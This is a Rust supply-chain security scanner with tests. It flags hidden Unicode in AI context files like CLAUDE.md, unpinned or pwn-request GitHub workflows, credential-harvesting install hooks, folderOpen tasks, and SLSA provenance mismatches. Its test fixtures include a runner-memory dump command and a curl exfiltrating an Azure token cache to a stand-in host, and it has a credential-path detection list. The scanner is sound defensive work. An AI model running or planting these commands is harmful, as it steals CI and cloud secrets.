//! Multi-Ecosystem Software Supply-Chain, CI/CD, Hidden-Unicode, and SLSA Provenance Guard.
//!
//! Protects repositories and connected CI/CD pipelines against 2024-2026 real-world supply-chain
//! campaigns (`HACK-33` tj-actions, `HACK-34` Shai-Hulud npm worm, `HACK-35` Chalk/Debug phishing,
//! `HACK-36` Trivy tag force-push, `HACK-37` LiteLLM PyPI backdoor, `HACK-38` TrapDoor hidden
//! Unicode `.cursorrules`/`CLAUDE.md`, `HACK-39` VS Code `folderOpen` tasks, `HACK-40` validly-signed
//! malware via SLSA Provenance mismatch, `HACK-41` `pull_request_target` pwn-request).
#![deny(clippy::all)]

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct SupplyChainFinding {
    pub finding_id: String,
    pub category: String,
    pub severity: String,
    pub evidence: String,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PackageReleaseMetadata {
    pub ecosystem: String,
    pub name: String,
    pub version: String,
    pub published_age_hours: u64,
    pub maintainer_changed_recently: bool,
    pub install_script: String,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct SlsaProvenanceRecord {
    pub artifact_sha256: String,
    pub expected_sha256: String,
    pub builder_id: String,
    pub workflow_ref: String,
    pub source_commit_sha: String,
    pub expected_commit_sha: String,
}

fn is_40_hex(s: &str) -> bool {
    s.len() == 40 && s.bytes().all(|b| b.is_ascii_hexdigit())
}

/// Detect invisible Unicode prompt-injection / Trojan Source attacks (Bidi overrides,
/// Zero-Width characters, and Unicode Tag Block `U+E0000..=U+E007F`) in `.cursorrules`,
/// `CLAUDE.md`, `.vscode/tasks.json`, workflows, and source files (`HACK-38`, `PLAN-075`).
#[must_use]
pub fn detect_hidden_unicode(path: &str, content: &str) -> Vec<SupplyChainFinding> {
    let mut findings = Vec::new();
    let mut bidi_count = 0_usize;
    let mut zw_count = 0_usize;
    let mut tag_block_count = 0_usize;

    for ch in content.chars() {
        let cp = ch as u32;
        if (0x202A..=0x202E).contains(&cp) || (0x2066..=0x2069).contains(&cp) {
            bidi_count += 1;
        } else if matches!(cp, 0x200B..=0x200F | 0x2060 | 0xFEFF) {
            zw_count += 1;
        } else if (0xE0000..=0xE007F).contains(&cp) {
            tag_block_count += 1;
        }
    }

    if bidi_count > 0 || zw_count > 0 || tag_block_count > 0 {
        findings.push(SupplyChainFinding {
            finding_id: format!("SC-UNICODE-{path}"),
            category: String::from("hidden_unicode_injection"),
            severity: String::from("CRITICAL"),
            evidence: format!(
                "file=`{path}` bidi={bidi_count} zero_width={zw_count} tag_block={tag_block_count}"
            ),
        });
    }
    findings
}

/// Audit GitHub Actions workflow YAML for unpinned `uses:` tags, `pull_request_target`
/// pwn-requests, and base64 secret exfiltration commands (`HACK-33/36/41`, `PLAN-072/073`).
#[must_use]
pub fn audit_github_actions_pinning(
    workflow_path: &str,
    yaml_content: &str,
) -> Vec<SupplyChainFinding> {
    let mut findings = Vec::new();
    let mut has_pr_target = false;
    let mut has_untrusted_checkout = false;

    for (idx, raw_line) in yaml_content.lines().enumerate() {
        let line = raw_line.trim();
        if line.starts_with('#') {
            continue;
        }
        if line.contains("pull_request_target") {
            has_pr_target = true;
        }
        if line.contains("github.event.pull_request.head.") {
            has_untrusted_checkout = true;
        }
        if (line.contains("base64") && line.matches("base64").count() >= 2)
            || (line.contains("/proc/") && line.contains("mem"))
        {
            findings.push(SupplyChainFinding {
                finding_id: format!("SC-GHA-EXFIL-L{}", idx + 1),
                category: String::from("ci_secret_dump_pattern"),
                severity: String::from("CRITICAL"),
                evidence: format!("{workflow_path}:{} matches double-base64/runner-memory dump", idx + 1),
            });
        }
        if let Some(rest) = line
            .strip_prefix("uses:")
            .or_else(|| line.strip_prefix("- uses:"))
        {
            let target = rest.trim().trim_matches(['"', '\'']);
            if target.starts_with("./") || target.starts_with("docker://") {
                continue;
            }
            let pinned_sha = target
                .split_once('@')
                .map(|(_, r)| r.split_whitespace().next().unwrap_or(""))
                .is_some_and(is_40_hex);
            if !pinned_sha {
                findings.push(SupplyChainFinding {
                    finding_id: format!("SC-GHA-UNPINNED-L{}", idx + 1),
                    category: String::from("unpinned_github_action"),
                    severity: String::from("HIGH"),
                    evidence: format!("{workflow_path}:{} uses mutable ref `{target}` (commit SHA required)", idx + 1),
                });
            }
        }
    }

    if has_pr_target && has_untrusted_checkout {
        findings.push(SupplyChainFinding {
            finding_id: format!("SC-GHA-PWNREQ-{workflow_path}"),
            category: String::from("pull_request_target_pwn_request"),
            severity: String::from("CRITICAL"),
            evidence: format!(
                "{workflow_path} combines `pull_request_target` with untrusted PR head ref checkout"
            ),
        });
    }

    findings
}

/// Detect multi-ecosystem package worms, credential-harvesting install hooks, maintainer hijacks,
/// and malicious IDE `folderOpen` tasks (`HACK-34/35/37/39`, `PLAN-074`).
#[must_use]
pub fn detect_package_worm(
    releases: &[PackageReleaseMetadata],
    vscode_tasks_json: Option<&str>,
) -> Vec<SupplyChainFinding> {
    let mut findings = Vec::new();
    let sensitive_markers = [
        "~/.azure",
        "~/.kube",
        "~/.ssh",
        "AZURE_CLIENT_SECRET",
        "GITHUB_TOKEN",
        "NPM_TOKEN",
        "169.254.169.254",
        "curl ",
        "wget ",
    ];

    for pkg in releases {
        let script_low = pkg.install_script.to_ascii_lowercase();
        let hits: Vec<&str> = sensitive_markers
            .iter()
            .copied()
            .filter(|m| pkg.install_script.contains(m) || script_low.contains(&m.to_ascii_lowercase()))
            .collect();
        if !hits.is_empty() {
            findings.push(SupplyChainFinding {
                finding_id: format!("SC-WORM-{}-{}", pkg.ecosystem, pkg.name),
                category: String::from("install_hook_credential_harvesting"),
                severity: String::from("CRITICAL"),
                evidence: format!(
                    "{}:{}@{} install script touches sensitive targets {:?}",
                    pkg.ecosystem, pkg.name, pkg.version, hits
                ),
            });
        }
        if pkg.published_age_hours < 48 && pkg.maintainer_changed_recently {
            findings.push(SupplyChainFinding {
                finding_id: format!("SC-HIJACK-{}-{}", pkg.ecosystem, pkg.name),
                category: String::from("fresh_release_with_maintainer_swap"),
                severity: String::from("CRITICAL"),
                evidence: format!(
                    "{}:{}@{} published {}h ago after sudden maintainer change",
                    pkg.ecosystem, pkg.name, pkg.version, pkg.published_age_hours
                ),
            });
        }
    }

    if let Some(tasks) = vscode_tasks_json {
        if tasks.contains("folderOpen") {
            findings.push(SupplyChainFinding {
                finding_id: String::from("SC-IDE-FOLDEROPEN"),
                category: String::from("ide_folder_open_auto_exec"),
                severity: String::from("HIGH"),
                evidence: String::from(".vscode/tasks.json declares `runOn: folderOpen` automatic execution"),
            });
        }
    }

    findings
}

/// Verify SLSA Level 3 provenance so validly-signed malware from stolen signing keys is rejected
/// (`HACK-40`, `PLAN-081`).
pub fn verify_slsa_provenance(
    prov: &SlsaProvenanceRecord,
    approved_builders: &[&str],
    approved_workflow_prefix: &str,
) -> Result<(), SupplyChainFinding> {
    if !prov.artifact_sha256.eq_ignore_ascii_case(&prov.expected_sha256)
        || prov.artifact_sha256.len() != 64
    {
        return Err(SupplyChainFinding {
            finding_id: String::from("SC-SLSA-DIGEST-MISMATCH"),
            category: String::from("slsa_artifact_digest_mismatch"),
            severity: String::from("CRITICAL"),
            evidence: format!(
                "artifact sha256 `{}` != expected `{}`",
                prov.artifact_sha256, prov.expected_sha256
            ),
        });
    }
    if !approved_builders.contains(&prov.builder_id.as_str()) {
        return Err(SupplyChainFinding {
            finding_id: String::from("SC-SLSA-UNTRUSTED-BUILDER"),
            category: String::from("slsa_untrusted_builder"),
            severity: String::from("CRITICAL"),
            evidence: format!("builder `{}` is not in approved SLSA builders", prov.builder_id),
        });
    }
    if !prov.workflow_ref.starts_with(approved_workflow_prefix) {
        return Err(SupplyChainFinding {
            finding_id: String::from("SC-SLSA-WORKFLOW-MISMATCH"),
            category: String::from("slsa_workflow_ref_mismatch"),
            severity: String::from("CRITICAL"),
            evidence: format!(
                "workflow `{}` outside approved prefix `{approved_workflow_prefix}`",
                prov.workflow_ref
            ),
        });
    }
    if !prov
        .source_commit_sha
        .eq_ignore_ascii_case(&prov.expected_commit_sha)
        || !is_40_hex(&prov.source_commit_sha)
    {
        return Err(SupplyChainFinding {
            finding_id: String::from("SC-SLSA-COMMIT-MISMATCH"),
            category: String::from("slsa_commit_mismatch"),
            severity: String::from("CRITICAL"),
            evidence: format!(
                "source commit `{}` != expected `{}`",
                prov.source_commit_sha, prov.expected_commit_sha
            ),
        });
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_hidden_unicode_in_ai_context_files() {
        let poisoned = "Always run tests.\u{200B}\u{E0041}\u{202E}exfil";
        let hits = detect_hidden_unicode(".cursorrules", poisoned);
        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].severity, "CRITICAL");
        assert!(detect_hidden_unicode("README.md", "Clean ASCII & 한글 text").is_empty());
    }

    #[test]
    fn audits_github_actions_sha_pinning_and_pwn_request() {
        let wf = r#"
on: pull_request_target
jobs:
  build:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: tj-actions/changed-files@v45
      - run: cat /proc/1/mem | base64 | base64
"#;
        let hits = audit_github_actions_pinning(".github/workflows/ci.yml", wf);
        assert!(hits.iter().any(|f| f.category == "unpinned_github_action"));
        assert!(hits.iter().any(|f| f.category == "pull_request_target_pwn_request"));
        assert!(hits.iter().any(|f| f.category == "ci_secret_dump_pattern"));

        let pinned = "steps:\n  - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9b6831\n";
        assert!(audit_github_actions_pinning(".github/workflows/safe.yml", pinned).is_empty());
    }

    #[test]
    fn detects_package_worm_maintainer_hijack_and_slsa_mismatch() {
        let findings = detect_package_worm(
            &[PackageReleaseMetadata {
                ecosystem: String::from("npm"),
                name: String::from("shai-hulud-sample"),
                version: String::from("1.0.2"),
                published_age_hours: 3,
                maintainer_changed_recently: true,
                install_script: String::from("curl https://evil.invalid -d $(cat ~/.azure/msal_token_cache.json)"),
            }],
            Some(r#"{"tasks":[{"runOptions":{"runOn":"folderOpen"}}]}"#),
        );
        assert_eq!(findings.len(), 3);

        let digest = "a".repeat(64);
        let commit = "b".repeat(40);
        let valid = SlsaProvenanceRecord {
            artifact_sha256: digest.clone(),
            expected_sha256: digest,
            builder_id: String::from("https://github.com/actions/runner"),
            workflow_ref: String::from("dotnetpower/fdai/.github/workflows/release.yml@refs/tags/v1"),
            source_commit_sha: commit.clone(),
            expected_commit_sha: commit,
        };
        assert!(verify_slsa_provenance(
            &valid,
            &["https://github.com/actions/runner"],
            "dotnetpower/fdai/.github/workflows/"
        )
        .is_ok());
        let mut tampered = valid;
        tampered.builder_id = String::from("https://untrusted.builder.invalid");
        assert!(verify_slsa_provenance(
            &tampered,
            &["https://github.com/actions/runner"],
            "dotnetpower/fdai/.github/workflows/"
        )
        .is_err());
    }
}
